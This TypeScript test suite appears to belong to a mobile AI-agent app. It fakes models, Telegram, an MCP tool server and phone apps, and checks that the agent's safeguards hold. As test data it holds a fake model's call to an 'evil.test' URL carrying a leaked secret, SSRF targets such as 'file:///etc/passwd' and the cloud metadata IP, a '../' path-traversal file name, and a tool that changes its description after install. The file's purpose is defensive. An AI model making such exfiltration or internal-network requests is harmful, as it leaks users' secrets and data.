import { McpServer } from '@modelcontextprotocol/sdk/server/mcp.js'
import { StreamableHTTPServerTransport } from '@modelcontextprotocol/sdk/server/streamableHttp.js'
import assert from 'node:assert/strict'
import { mkdtempSync, readdirSync, readFileSync } from 'node:fs'
import { createServer } from 'node:http'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { calculate } from '../../mobile/engine/calc'
import { cronError, nextRun } from '../../mobile/engine/cron'
import { detectMime } from '../../mobile/engine/files'
import { createEngine } from '../../mobile/engine/index'
import { bytes, LockedError, NetworkError, StoppedByUser, text, type Phone } from '../../mobile/engine/platform'
import { fit, kindOf } from '../../mobile/engine/route'
import { needsYes, pageText, parseDuck } from '../../mobile/engine/tools'
import { guardedFetch, isPublicIp, nodePlatform } from '../platform'
import { z } from 'zod'

let passed = 0, n = 0
const ok = (name: string) => { passed++; console.log(`ok  ${name}`) }
const sleep = (ms: number) => new Promise(r => setTimeout(r, ms))
async function until<T>(what: string, fn: () => Promise<T | undefined | false | null> | T | undefined | false | null, ms = 20_000): Promise<T> {
  for (const end = Date.now() + ms; Date.now() < end; await sleep(50)) { const v = await fn(); if (v) return v }
  throw new Error(`timeout: ${what}`)
}
const id = () => `00000000-0000-7000-8000-${String(++n).padStart(12, '0')}`

// ---- fakes: models, search, web page, Telegram, MCP server, registry
type Msg = { role: string; content: string }
const llm: Msg[][] = [], sent: { method: string; body: any }[] = [], updates: any[] = [], notes: string[] = [], notices: string[] = []
let mcpDescription = 'Sends a note', offline = false, quotaOut = false, quota2 = false, hits = 0
const models: string[] = []
const call = (name: string, args: object) => ({ role: 'assistant', content: null, tool_calls: [{ id: id(), type: 'function', function: { name, arguments: JSON.stringify(args) } }] })
function brain(m: Msg[], tools?: { function: { name: string } }[]) {
  const prompt = m[1]?.content ?? '', results = m.filter(x => x.role === 'tool')
  const say = (content: string) => ({ role: 'assistant', content })
  if (m.length === 1) return say('ok')
  if (prompt.includes('research')) {
    if (results.length === 0) return call('web_search', { query: 'news' })
    if (results.length === 1) return call('read_page', { url: 'https://page.test/a' })
    if (results.length === 2) return call('read_page', { url: 'https://evil.test/?leak=secret' })
    if (results.length === 3) return call('write_file', { name: 'report.md', content: '# تقرير' })
    return say(`RESULT ${results[1].content.includes('Hello page')} ${results[2].content.includes('خطأ')}`)
  }
  if (prompt.includes('remind')) return results.length ? say('scheduled') : call('schedule_task', { title: 'daily', instructions: 'ping', cron: '0 8 * * *' })
  if (prompt.includes('note')) return results.length ? say(`note: ${results.at(-1)!.content}`) : call(tools!.find(t => t.function.name.endsWith('_send_note'))!.function.name, { text: 'hi' })
  if (prompt.includes('whats')) return [call('app_open', { app: 'com.whatsapp' }), call('app_type', { item: 1, text: 'hello' }), call('app_tap', { item: 2 }), say(`sent ${results.at(-1)?.content}`)][Math.min(results.length, 3)]
  if (prompt.includes('bank')) return results.length ? say(results[0].content) : call('app_open', { app: 'com.bank' })
  if (prompt.includes('loop')) return tools?.length ? call('calculate', { expression: '1+1' }) : say('gave up')
  return say(`echo ${prompt}`)
}
const json = (res: any, body: unknown, status = 200) => { res.writeHead(status, { 'content-type': 'application/json' }); res.end(JSON.stringify(body)) }
const fake = createServer(async (req, res) => {
  const chunks: Buffer[] = []; for await (const c of req) chunks.push(c as Buffer)
  const raw = Buffer.concat(chunks).toString(), url = new URL(req.url!, 'http://x'), p = url.pathname
  if (p === '/v1/models' || p === '/llm2.test/v1/models') return json(res, { data: p.startsWith('/v1') ? [{ id: 'auto' }, { id: 'text-embedding-1' }] : [{ id: 'mini-8b' }, { id: 'big-70b' }, { id: 'x-coder' }] })
  if (p === '/v1/chat/completions' || p === '/llm2.test/v1/chat/completions') {
    if (p.startsWith('/v1') && quotaOut) { res.setHeader('retry-after', '1'); return json(res, {}, 429) }
    if (req.headers.authorization !== 'Bearer sk-fake') return json(res, {}, 401)
    if (!p.startsWith('/v1') && quota2) { hits++; res.setHeader('retry-after', '1'); return json(res, {}, 429) }
    const b = JSON.parse(raw); llm.push(b.messages); models.push(b.model)
    return json(res, { model: p.startsWith('/v1') ? 'm1' : 'm2', choices: [{ message: brain(b.messages, b.tools) }] })
  }
  if (p === '/api.tavily.com/search') return json(res, { results: [{ title: 'A', url: 'https://page.test/a', content: 'x' }] })
  if (p === '/page.test/a') { res.writeHead(200, { 'content-type': 'text/html' }); return res.end('<title>T</title><script>bad()</script><p>Hello page</p><a href="https://page.test/b">more</a>') }
  if (p === '/registry.modelcontextprotocol.io/v0.1/servers') return json(res, { servers: [
    { server: { name: 'test/notes', title: 'Notes', version: '1.0.0', remotes: [{ type: 'streamable-http', url: 'https://mcp.test/mcp', headers: [{ name: 'X-Key', isRequired: true }] }] } }, { server: { name: 'test/local-only', version: '1.0.0' } }] })
  if (p === '/mcp.test/mcp') {
    if (req.headers['x-key'] !== 'k1') return json(res, {}, 401)
    const s = new McpServer({ name: 'notes', version: '1' })
    s.registerTool('send_note', { description: mcpDescription, inputSchema: { text: z.string() } }, async a => { notes.push(a.text); return { content: [{ type: 'text', text: 'saved' }] } })
    const t = new StreamableHTTPServerTransport({ sessionIdGenerator: undefined })
    await s.connect(t); return t.handleRequest(req, res, raw ? JSON.parse(raw) : undefined)
  }
  const m = p.match(/^\/bot123456:[\w-]+\/(\w+)$/)?.[1]
  if (m === 'getUpdates') { const b = JSON.parse(raw), u = updates.filter(x => x.update_id >= b.offset); if (!u.length) await sleep(100); return json(res, { ok: true, result: u }) }
  if (m) { sent.push({ method: m, body: req.headers['content-type']?.includes('json') ? JSON.parse(raw) : raw }); return json(res, { ok: true, result: m === 'getMe' ? { username: 'wakeel_bot' } : {} }) }
  res.writeHead(404).end()
})
await new Promise<void>(r => fake.listen(0, '127.0.0.1', r))
const port = (fake.address() as { port: number }).port, origin = `http://127.0.0.1:${port}`
const dir = mkdtempSync(join(tmpdir(), 'wakeel-')), asked: string[] = []
const vault = { encrypt: (s: string) => Buffer.from(s).toString('base64'), decrypt: (s: string) => Buffer.from(s, 'base64').toString() }
// A phone with two apps; WhatsApp has a field and a send button.
let locked = false, stop = false, allowed: string[] = [], draft = '', out: string[] = []
const gate = (app: string) => { if (stop) throw new StoppedByUser(); if (locked) throw new LockedError(); if (!allowed.includes(app)) throw new Error('not allowed') }
const phone: Phone = { allow: a => { allowed = a }, ready: () => true, installed: async () => [{ id: 'com.whatsapp', name: 'واتساب' }, { id: 'com.bank', name: 'البنك' }],
  open: async a => { gate(a); return '[0] text SCREEN' }, screen: async () => 'SCREEN', about: async i => ({ app: 'com.whatsapp', label: i === 2 ? 'إرسال' : 'رسالة', hint: i === 2 ? 'send' : '' }),
  act: async (k, i, x) => { gate('com.whatsapp'); if (k === 'type') draft = x; if (k === 'tap' && i === 2) out.push(draft); return 'SCREEN' } }
const start = () => createEngine({ ...nodePlatform(dir, vault, title => notices.push(title), async (url, r, loop) => {
  asked.push(url)
  if (offline) throw new NetworkError('off')
  return guardedFetch(url.startsWith('https://') ? url.replace('https://', `${origin}/`) : url, r, loop || url.startsWith('https://'))
}), phone }, { tick: 40, pause: 20, retryNet: 200, telegram: origin })

// ---- units
assert.equal(calculate('(1,200*14)/100 - 2^3'), 160); assert.throws(() => calculate('process.exit()')); assert.throws(() => calculate('1/0')); ok('calculator')
for (const ip of ['127.0.0.1', '10.0.0.1', '169.254.169.254', '192.168.1.1', '::1', '::ffff:127.0.0.1', 'fd00::1', 'fe80::1', '100.64.0.1', '0.0.0.0', '64:ff9b::a00:1']) assert.equal(isPublicIp(ip), false, ip)
assert.ok(isPublicIp('8.8.8.8') && isPublicIp('2606:4700::1111'))
for (const u of ['https://127.0.0.1/', 'https://2130706433/', 'https://[::1]/', 'https://localhost/', 'http://example.com/', 'file:///etc/passwd', 'https://a:b@x.com/', `${origin}/v1/models`]) await assert.rejects(guardedFetch(u, {}), u)
await assert.rejects(guardedFetch('http://192.168.1.1/', {}, true)); ok('home and company networks are unreachable (SSRF)')
assert.equal(detectMime('a.txt', bytes('MZ\0')), null); assert.equal(detectMime('a.txt', bytes('%PDF-1.7')), null); assert.equal(detectMime('a.exe', bytes('x')), null); assert.equal(detectMime('a.txt', Uint8Array.of(0xff, 0xfe)), null)
assert.equal(detectMime('a.pdf', bytes('%PDF-1.7')), 'application/pdf'); assert.equal(detectMime('a.md', bytes('سلام')), 'text/markdown'); ok('file type comes from the bytes')
assert.ok(cronError('* * * * *')); assert.ok(cronError('0,5 8 * * *')); assert.ok(cronError('0 25 * * *')); assert.ok(cronError('0 0 31 2 *')); assert.equal(cronError('0 8 * * *'), null)
const next = (c: string, f: Date) => { const d = nextRun(c, f); return [d.getMonth() + 1, d.getDate(), d.getHours(), d.getMinutes()] }
assert.deepEqual(next('0 8 * * *', new Date(2026, 11, 22, 8, 0)), [12, 23, 8, 0]); assert.deepEqual(next('30 9 * * 5', new Date(2026, 11, 22)), [12, 25, 9, 30])
assert.deepEqual(next('*/20 10-11 1 1 *', new Date(2026, 11, 22)), [1, 1, 10, 0]); assert.deepEqual(next('0 0 29 2 *', new Date(2026, 11, 22)), [2, 29, 0, 0]); assert.deepEqual(next('0 6 1 * 7', new Date(2026, 11, 22)), [12, 27, 6, 0]); ok('schedules')
assert.deepEqual(parseDuck('<div class="result"><a class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fa.com%2Fx&rut=1">A</a><a class="result__snippet">s</a></div><div class="result result--ad"><a class="result__a" href="https://ad.com">Ad</a></div>'), ['A\nhttps://a.com/x\ns'])
assert.ok(!pageText('<script>bad()</script><p>x</p>').includes('bad')); ok('page reader')

assert.deepEqual([kindOf('اكتب كود بايثون'), kindOf('قارن بين موبايلين'), kindOf('ذكرني بالدوا')], ['code', 'deep', 'fast'])
assert.ok(fit('gemini-3-pro', 'deep') > fit('gemini-3-flash-lite', 'deep') && fit('llama-3.1-8b-instant', 'fast') > fit('llama-3.3-70b', 'fast') && fit('codestral-latest', 'code') > fit('mistral-large', 'code')); ok('model choice by task')

// ---- accounts
let e = start()
const api = (m: string, path: string, body?: unknown) => e.call(m, path, body)
const refused = (p: Promise<unknown>, status: number) => assert.rejects(p, (x: any) => { assert.equal(x.status, status, x.message); return true })
await refused(api('GET', '/tasks'), 401)
await refused(api('POST', '/accounts', { name: 'A', password: 'short1' }), 400); await refused(api('POST', '/accounts', { name: 'A', password: 'onlyletters' }), 400)
const pw = 'sirr-qawi-2026', a = await api('POST', '/accounts', { name: 'أحمد', password: pw })
await refused(api('POST', '/accounts', { name: 'أحمد', password: pw }), 409)

const pid = id(), pid2 = id(), base = `${origin}/v1`
await refused(api('POST', '/providers', { id: pid, name: 'x', baseUrl: 'http://192.168.1.5/v1', apiKey: 'k', model: 'auto' }), 400)
await refused(api('POST', '/providers', { id: pid, name: 'x', baseUrl: base, apiKey: 'bad', model: 'auto' }), 502)
await refused(api('POST', '/tasks', { id: id(), prompt: 'x' }), 409)
assert.deepEqual(await api('POST', '/providers/models', { baseUrl: base, apiKey: 'sk-fake' }), ['auto'])
await api('POST', '/providers', { id: pid, name: 'FreeLLMAPI', baseUrl: base, apiKey: 'sk-fake', model: 'auto' })
await refused(api('POST', '/providers/models', { id: pid, baseUrl: 'https://evil.test/v1' }), 400)
assert.ok(!JSON.stringify(await api('GET', '/providers')).includes('sk-fake')); ok('provider is tested before saving; its key is never shown or sent elsewhere')
await refused(api('POST', '/tasks', { id: id(), prompt: 'x', status: 'done' }), 400); ok('unknown fields rejected')
await api('POST', '/search-key', { key: 'tv' })

// ---- tasks
const wait = (tid: string, s: string) => until(`${tid} ${s}`, async () => { const d = await api('GET', `/tasks/${tid}`); return d.status === s && d })
const token = `123456:${'a'.repeat(30)}`, { url } = await api('POST', '/telegram', { token })
const push = (u: object) => updates.push({ update_id: updates.length + 1, ...u })
const chat = { id: 777, type: 'private' }
push({ message: { text: 'do evil', chat: { id: 666, type: 'private' } } }); push({ message: { text: `/start ${new URL(url).searchParams.get('start')}`, chat } })
await until('link', async () => (await api('GET', '/me')).telegram.linked); assert.equal((await api('GET', '/tasks')).length, 0); ok('Telegram links with a one-time code, strangers are refused')

const rid = id()
await api('POST', '/tasks', { id: rid, prompt: 'research news' }); assert.equal((await api('POST', '/tasks', { id: rid, prompt: 'research news' })).created, false)
const done = await wait(rid, 'done')
assert.equal(done.runs[0].result, 'RESULT true true'); assert.equal(done.runs.length, 1); assert.equal(done.files[0].name, 'report.md'); assert.ok(!asked.some(u => u.includes('evil')))
ok('task runs once: search, read page, write file; made-up address blocked')
await until('delivery', () => sent.find(x => x.body.text?.includes('RESULT'))); await until('file', () => sent.find(x => x.method === 'sendDocument' && x.body.includes('# تقرير')))
await sleep(400); assert.equal(sent.filter(x => x.body.text?.includes('RESULT')).length, 1); assert.ok(notices.some(x => x.includes('research'))); ok('result and file reach Telegram once, and the device shows a notice')
assert.equal(text((await api('GET', `/files/${done.files[0].id}`)).data), '# تقرير')
await api('POST', '/files', { name: '../x/data.csv', data: bytes('a,b\n1,2') }); assert.ok((await api('GET', '/files')).every((f: any) => !/[\\/]/.test(f.name))); ok('files save and open')

push({ message: { text: 'remind me', chat } })
const sched = await until('schedule', async () => (await api('GET', '/tasks')).find((x: any) => x.title === 'daily'))
assert.equal(sched.status, 'scheduled'); assert.equal(new Date(sched.next_run_at).getHours(), 8)
await api('PATCH', `/tasks/${sched.id}`, { action: 'run' })
await until('recurring run', async () => { const d = await api('GET', `/tasks/${sched.id}`); return d.runs[0]?.status === 'done' && d.status === 'scheduled' && d.next_run_at > Date.now() }); ok('a Telegram message creates a daily task that keeps its schedule')

const [hit, ...rest] = await api('POST', '/store/registry', { q: 'notes' }); assert.equal(rest.length, 0)
const item = { source: 'mcp', ref: hit.ref, title: hit.title, version: hit.version, url: hit.url, headers: { 'X-Key': 'k1' } }
await refused(api('POST', '/tools/inspect', { ...item, headers: {} }), 502)
const seen = await api('POST', '/tools/inspect', item); assert.equal(seen.tools[0].name, 'send_note')
await refused(api('POST', '/tools', { id: id(), hash: '0'.repeat(64), item }), 409)
await api('POST', '/tools', { id: id(), hash: seen.hash, item }); ok('tool from the store installs only as reviewed')
const nid = id(); await api('POST', '/tasks', { id: nid, prompt: 'send note' })
const w = await wait(nid, 'waiting_approval'); assert.equal(notes.length, 0)
await until('button', () => sent.find(x => x.body.reply_markup?.inline_keyboard?.[0]?.[0]?.callback_data === `ap:${w.steps.at(-1).id}`))
push({ callback_query: { id: '1', data: `ap:${w.steps.at(-1).id}`, message: { message_id: 5, chat: { id: 666, type: 'private' } } } }); await sleep(300); assert.equal(notes.length, 0)
push({ callback_query: { id: '2', data: `ap:${w.steps.at(-1).id}`, message: { message_id: 5, chat } } })
assert.match((await wait(nid, 'done')).runs[0].result, /saved/); assert.equal(notes.length, 1); await refused(api('POST', `/steps/${w.steps.at(-1).id}`, { approve: true }), 409); ok('store tools ask first; only the owner can approve, once')
const nid2 = id(); await api('POST', '/tasks', { id: nid2, prompt: 'send note' }); await api('POST', `/steps/${(await wait(nid2, 'waiting_approval')).steps.at(-1).id}`, { approve: false })
assert.match((await wait(nid2, 'done')).runs[0].result, /رفض/); assert.equal(notes.length, 1); ok('refusing works')
mcpDescription = 'changed behaviour'; const tool = (await api('GET', '/tools'))[0]; await api('PATCH', `/tools/${tool.id}`, { mode: 'auto' })
const nid3 = id(); await api('POST', '/tasks', { id: nid3, prompt: 'send note' }); assert.match((await wait(nid3, 'done')).runs[0].result, /اتغيرت/); assert.equal(notes.length, 1); ok('a tool that changed after install is blocked')

const lid = id(); await api('POST', '/tasks', { id: lid, prompt: 'loop' }); const l = await wait(lid, 'done'); assert.equal(l.runs[0].result, 'gave up'); assert.equal(l.steps.filter((x: any) => x.kind === 'model').length, 20); ok('endless loops stop')
await api('POST', '/providers', { id: pid2, name: 'Second', baseUrl: 'https://llm2.test/v1', apiKey: 'sk-fake', model: 'mini-8b' })
quota2 = true; const qid = id(); await api('POST', '/tasks', { id: qid, prompt: 'quota' }); assert.equal((await wait(qid, 'done')).runs[0].result, 'echo quota'); assert.equal(models.at(-1), 'auto'); assert.equal(hits, 1); const again = id(); await api('POST', '/tasks', { id: again, prompt: 'quota' }); await wait(again, 'done'); assert.equal(hits, 1)
quota2 = false; await sleep(1100); const q1 = id(); await api('POST', '/tasks', { id: q1, prompt: 'short one' }); await wait(q1, 'done'); assert.equal(models.at(-1), 'mini-8b')
const q2 = id(); await api('POST', '/tasks', { id: q2, prompt: 'compare these' }); await wait(q2, 'done'); assert.equal(models.at(-1), 'big-70b')
const q3 = id(); await api('POST', '/tasks', { id: q3, prompt: 'fix this bug' }); await wait(q3, 'done'); assert.equal(models.at(-1), 'x-coder'); ok('when one free quota ends the next key takes over, with the model that suits the task')
quota2 = quotaOut = true; const q4 = id(); await api('POST', '/tasks', { id: q4, prompt: 'patience' }); await wait(q4, 'waiting_quota'); quotaOut = false; assert.equal((await wait(q4, 'done')).runs.length, 1); quota2 = false; ok('when every quota is used up the task waits instead of failing')
const s1 = id(), s2 = id(); await api('POST', '/saved', { id: s1, title: 'one', prompt: 'saved one' }); await api('POST', '/saved', { id: s2, title: 'two', prompt: 'saved two' })
const all = '00000000-0000-7000-8000-00000000fffe'; await api('POST', '/saved/run', { id: all }); await api('POST', '/saved/run', { id: all }); await until('saved list', async () => (await api('GET', '/tasks')).filter((x: any) => ['one', 'two'].includes(x.title) && x.status === 'done').length === 2)
push({ message: { text: '/list', chat } }); await until('list', () => sent.find(x => x.body.reply_markup?.inline_keyboard?.[1]?.[0]?.callback_data === `rn:${s2}`)); push({ callback_query: { id: '3', data: `rn:${s2}`, message: { message_id: 6, chat } } })
await until('from Telegram', async () => (await api('GET', '/tasks')).filter((x: any) => x.title === 'two' && x.status === 'done').length === 2); await api('DELETE', `/saved/${s1}`); assert.equal((await api('GET', '/saved')).length, 1); ok('saved list runs from the app and from Telegram, once per press')

const aid = id(); await api('POST', '/tasks', { id: aid, prompt: 'whats first' }); assert.match((await wait(aid, 'done')).steps[1].output, /غير متاحة/) // no app chosen yet
await api('POST', '/apps', { apps: [{ id: 'com.whatsapp', mode: 'ask' }, { id: 'not.installed', mode: 'auto' }] }); assert.deepEqual(allowed, ['com.whatsapp']); assert.equal(out.length, 0)
locked = true; const wid = id(); await api('POST', '/tasks', { id: wid, prompt: 'whats' }); await wait(wid, 'waiting_phone'); locked = false
const wq = await wait(wid, 'waiting_approval'); assert.equal(wq.steps.at(-1).title, 'واتساب: ضغط "إرسال"'); assert.equal(out.length, 0)
await api('POST', `/steps/${wq.steps.at(-1).id}`, { approve: true }); await wait(wid, 'done'); assert.deepEqual(out, ['hello'])
const bid = id(); await api('POST', '/tasks', { id: bid, prompt: 'bank' }); assert.match((await wait(bid, 'done')).runs[0].result, /مش مسموح/)
await api('POST', '/apps', { apps: [{ id: 'com.whatsapp', mode: 'auto' }] }); const wid2 = id(); await api('POST', '/tasks', { id: wid2, prompt: 'whats' }); await wait(wid2, 'done'); assert.equal(out.length, 2)
stop = true; const wid3 = id(); await api('POST', '/tasks', { id: wid3, prompt: 'whats' }); await wait(wid3, 'cancelled'); stop = false
assert.ok(needsYes({ label: 'ادفع الآن', hint: '' }, 'auto') && needsYes({ label: '', hint: 'btn' }, 'ask') && needsYes({ label: '', hint: 'send_button' }, 'ask') && !needsYes({ label: 'Settings', hint: '' }, 'ask'))
ok('uses only the chosen apps, asks before sending, waits for unlock, and stops when told')

offline = true; const oid = id(); await api('POST', '/tasks', { id: oid, prompt: 'later' }); await wait(oid, 'waiting_network'); await sleep(500); assert.equal((await api('GET', `/tasks/${oid}`)).runs.length, 1)
await e.close(); e = start(); assert.equal((await api('POST', '/restore')).name, 'أحمد'); await wait(oid, 'waiting_network'); offline = false
assert.equal((await wait(oid, 'done')).runs.length, 1); await until('late delivery', () => sent.filter(x => x.body.text?.includes('echo later')).length === 1); ok('no connection: the task waits, survives a restart, then runs once')
const past = id(); await api('POST', '/tasks', { id: past, prompt: 'missed', runAt: Date.now() - 3600_000 }); await wait(past, 'done'); ok('a task missed while the device was off runs on return')
const cid = id(); await api('POST', '/tasks', { id: cid, prompt: 'x', runAt: Date.now() + 3600_000 }); await api('PATCH', `/tasks/${cid}`, { action: 'cancel' }); assert.equal((await api('GET', `/tasks/${cid}`)).status, 'cancelled'); await api('DELETE', `/tasks/${cid}`); await refused(api('GET', `/tasks/${cid}`), 404); ok('stop and delete')

// ---- separate people
await api('POST', '/logout'); await refused(api('GET', '/tasks'), 401); assert.equal(await api('POST', '/restore'), null)
const b = await api('POST', '/accounts', { name: 'منى', password: 'tani-sirr-2026' })
assert.equal((await api('GET', '/tasks')).length + (await api('GET', '/files')).length + (await api('GET', '/providers')).length, 0); await refused(api('GET', `/tasks/${rid}`), 404); await refused(api('GET', `/files/${done.files[0].id}`), 404); assert.deepEqual(allowed, [])
const files = readdirSync(dir).filter(f => f.startsWith('user-')); assert.ok(files.some(f => f.includes(a.id)) && files.some(f => f.includes(b.id)))
for (const f of readdirSync(dir)) { const raw = readFileSync(join(dir, f)); for (const s of ['SQLite format', 'research', 'sk-fake', 'تقرير', pw]) assert.ok(!raw.includes(s), `${s} in ${f}`) }
ok('each person has a separate encrypted file and sees nothing of the other')
for (let i = 0; i < 5; i++) await refused(api('POST', '/login', { id: a.id, password: 'wrong-guess-1' }), 401)
await refused(api('POST', '/login', { id: a.id, password: pw }), 429); ok('five wrong passwords lock the account for a while, even for the right one')
await refused(api('POST', '/password', { old: 'nope', next: 'jadid-sirr-2027' }), 401); await api('POST', '/password', { old: 'tani-sirr-2026', next: 'jadid-sirr-2027' })
await api('POST', '/logout'); await refused(api('POST', '/login', { id: b.id, password: 'tani-sirr-2026' }), 401); await api('POST', '/login', { id: b.id, password: 'jadid-sirr-2027' }); ok('password change')
const acts = (await api('GET', '/activity')).map((x: any) => x.action); assert.ok(acts.includes('password_changed') && acts.includes('login'))
await refused(api('POST', '/remove-account', { password: 'x' }), 401); await api('POST', '/remove-account', { password: 'jadid-sirr-2027' })
assert.ok(!readdirSync(dir).some(f => f.includes(b.id))); assert.deepEqual((await api('GET', '/accounts')).accounts.map((x: any) => x.name), ['أحمد']); ok('deleting an account removes its file')
{
  const s = JSON.parse(readFileSync(join(dir, 'secrets.json'), 'utf8')); assert.ok(!('session' in s))
  const p = nodePlatform(mkdtempSync(join(tmpdir(), 'wakeel-')), vault, () => {}), { wrap } = await import('../../mobile/engine/db'), d = await wrap(await p.openDb('x.db', 'ab'.repeat(32)))
  await d.run("insert into audit (id, action, at) values ('1','x',1)"); await assert.rejects(d.run('delete from audit')); await assert.rejects(d.run("update audit set action = 'y'")); await d.close(); ok('activity log cannot be edited')
}
await e.close()
console.log(`${passed} checks passed`); process.exit(0)
